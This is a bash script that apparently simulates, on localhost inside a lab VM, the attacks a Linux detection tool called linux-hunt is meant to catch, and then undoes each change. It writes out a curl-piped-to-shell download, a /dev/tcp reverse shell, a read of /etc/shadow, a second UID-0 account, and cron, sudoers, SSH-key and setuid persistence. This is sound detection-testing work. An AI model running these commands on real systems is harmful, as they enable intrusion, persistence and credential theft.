#!/usr/bin/env bash
# Simulate each attack linux-hunt detects, safely, against this VM only:
# everything talks to 127.0.0.1 and every change is undone at the end.
# Usage (inside the lab VM):  sudo bash lab/attacks.sh
source "$(dirname "$0")/common.sh"
require_root
require_lab

work=$(mktemp -d)
cleanup() {
  userdel -f lhtest0 2>/dev/null || true
  rm -f /etc/cron.d/linux-hunt-test /etc/sudoers.d/99-linux-hunt-test /tmp/lh-suid /root/.ash_history
  sed -i '/# linux-hunt test/d' /root/.ssh/authorized_keys 2>/dev/null || true
  kill "${http_pid:-}" 2>/dev/null || true
  rm -rf "$work"
}
trap cleanup EXIT

capture_start

step "LH-005 download piped into a shell"
echo 'echo "linux-hunt harmless payload ran"' > "$work/x.sh"
python3 -m http.server 8000 --bind 127.0.0.1 --directory "$work" &>/dev/null &
http_pid=$!
sleep 1
bash -c 'curl -s http://127.0.0.1:8000/x.sh | sh'

step "LH-004 reverse shell to a local listener"
timeout 5 nc -l 127.0.0.1 4444 < /dev/null > /dev/null &
sleep 1
timeout 3 bash -c 'bash -i >& /dev/tcp/127.0.0.1/4444 0>&1' || true

step "LH-007 read password hashes"
cat /etc/shadow > /dev/null

step "LH-002 second root account"
useradd -o -u 0 -M -s /usr/sbin/nologin lhtest0

step "LH-006 authorized_keys changed"
echo "# linux-hunt test" >> /root/.ssh/authorized_keys

step "LH-001 cron persistence"
echo "# linux-hunt test" > /etc/cron.d/linux-hunt-test

step "LH-008 setuid copy and sudoers drop-in"
cp /bin/true /tmp/lh-suid
chmod 4755 /tmp/lh-suid
echo "# linux-hunt test" > /etc/sudoers.d/99-linux-hunt-test
chmod 440 /etc/sudoers.d/99-linux-hunt-test

step "LH-003 history file removed"
echo "fake" > /root/.ash_history
rm -f /root/.ash_history

capture_end attacks
echo "Cleanup runs now. Cleanup actions are in the log too, after the capture ends."
